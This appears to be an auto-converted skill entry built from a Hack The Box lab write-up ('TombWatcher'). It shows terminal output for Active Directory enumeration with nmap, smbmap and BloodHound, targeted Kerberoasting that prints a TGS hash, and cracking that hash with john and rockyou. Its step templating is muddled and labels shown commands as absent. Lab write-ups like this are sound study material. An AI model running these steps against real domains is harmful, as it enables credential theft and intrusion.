---
id: challenge-nmap-65f745
name: Nmap (71e24a)
description: The Active Directory machine is not difficult, but the process is relatively long. It is suitable for beginners of AD environment to practice.
category: misc
triggers: [nmap, ai_prompt_injection, ctf 11]
tools: [nmap, python, john, evil-winrm]
artifacts: [.zip, .txt]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-ctf11-0fe9e044674f
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
optional_tools: [impacket, bloodhound]
---
# Nmap

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-ctf11-0fe9e044674f.json` (`TECH-99674D2ABDAF6615`)
**Source validation:** `imported`

## When to use

- Nmap
- ai_prompt_injection
- CTF 11

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** ┌──(wither㉿localhost)-[~/Templates/htb-labs/TombWatcher] └─$ nmap -sC -sV -Pn {target_ip} -oN ./nmap.txt Starting Nmap 7.95 ( https://nmap.org ) at 2025-07-15 03:19 AEST Nmap scan report for {target_ip} Host is up (0.32s latency). Not shown: 987 filtered tcp ports (no-response) PORT STATE SERVICE VERSION 53/tcp open domain Simple DNS Plus 80/tcp open http Microsoft IIS httpd 10.0 |_http-server-header: Microsoft-IIS/10.0 | http-methods: |_ Potentially risky methods: TRACE |_http-title: IIS Window

### 2. Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** Machine Information As is common in real life Windows pentests, you will start the TombWatcher box with credentials for the following account: henry / H3nry_987TGV!

### 3. Documented command 3

Run the documented command 3 and inspect its output.

**Expected:** ┌──(wither㉿localhost)-[~/Templates/htb-labs/TombWatcher] └─$ smbmap -H {target_ip} -u herny -p H3nry_987TGV! ________ ___ ___ _______ ___ ___ __ _______ /" )|" \ /" || _ "\ |" \ /" | /""\ | __ "\ (: \___/ \ \ // |(. |_) :) \ \ // | / \ (. |__) :) \___ \ /\ \/. ||: \/ /\ \/. | /' /\ \ |: ____/ __/ \ |: \. |(| _ \ |: \. | // __' \ (| / /" \ :) |. \ /: ||: |_) :)|. \ /: | / / \ \ /|__/ \ (_______/ |___|\__/|___|(_______/ |___|\__/|___|(___/ \___)(_______) -------------------------------------------

### 4. Documented command 4

Run the documented command 4 and inspect its output. Documented artifact: ┌──(wither㉿localhost)-[~/Templates/htb-labs/TombWatcher] └─$ sudo ntpdate DC01.tombwatcher.htb 2025-07-14 22:06:02.926938 (+1000) -19267.442649 +/- 0.290216 DC01.tombwatcher.htb {target_ip} s1 no-leap CLOCK: time stepped by -19267.442649 ┌──(wither㉿localhost)-[~/Templates/htb-labs/TombWatcher] └─$ bloodhound-python -u henry -p H3nry_987TGV! -k -ns {target_ip} -c All -d tombwatcher.htb --zip INFO: BloodHound.py for BloodHound LEGACY (BloodHound 4.2 and 4.3) INFO: Found AD domain: tombwatcher.htb INFO: Getting TGT for user INFO: Connecting to LDAP server: dc01.tombwatcher.htb INFO: Found 1 domains INFO: Found 1 domains in the forest INFO: Found 1 computers INFO: Connecting to LDAP server: dc01.tombwatcher.htb INFO: Found 9 users INFO: Found 53 groups INFO: Found 2 gpos INFO: Found 2 ous INFO: Found 19 containers INFO: Found 0 trusts INFO: Starting computer enumeration with 10 workers INFO: Querying computer: DC01.t

### 5. Documented command 5

Run the documented command 5 and inspect its output.

**Expected:** ┌──(wither㉿localhost)-[~/Templates/htb-labs/TombWatcher] └─$ python3 /opt/targetedKerberoast/targetedKerberoast.py -v -d tombwatcher.htb -u henry -p 'H3nry_987TGV!' [*] Starting kerberoast attacks [*] Fetching usernames from Active Directory with LDAP [VERBOSE] SPN added successfully for (Alfred) [+] Printing hash for (Alfred) $krb5tgs$23$*Alfred$TOMBWATCHER.HTB$tombwatcher.htb/Alfred*$e778f5f074e8ccf66729718fe773fab4$55fd3cb7afc8ae3823a8bc0989cf07e3cef24c30f0c801b6361434961f1ad76d840173b25cc1d6

### 6. Documented command 6

Run the documented command 6 and inspect its output. Documented artifact: ┌──(wither㉿localhost)-[~/Templates/htb-labs/TombWatcher] └─$ john alfred.hash --wordlist=/usr/share/wordlists/rockyou.txt Using default input encoding: UTF-8 Loaded 1 password hash (krb5tgs, Kerberos 5 TGS etype 23 [MD4 HMAC-MD5 RC4]) Will run 2 OpenMP threads Press 'q' or Ctrl-C to abort, almost any other key for status basketball (?) 1g 0:00:00:00 DONE (2025-07-14 22:12) 100.0g/s 409600p/s 409600c/s 409600C/s 123456..oooooo Use the "--show" option to display all of the cracked passwords reliably Session completed.

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
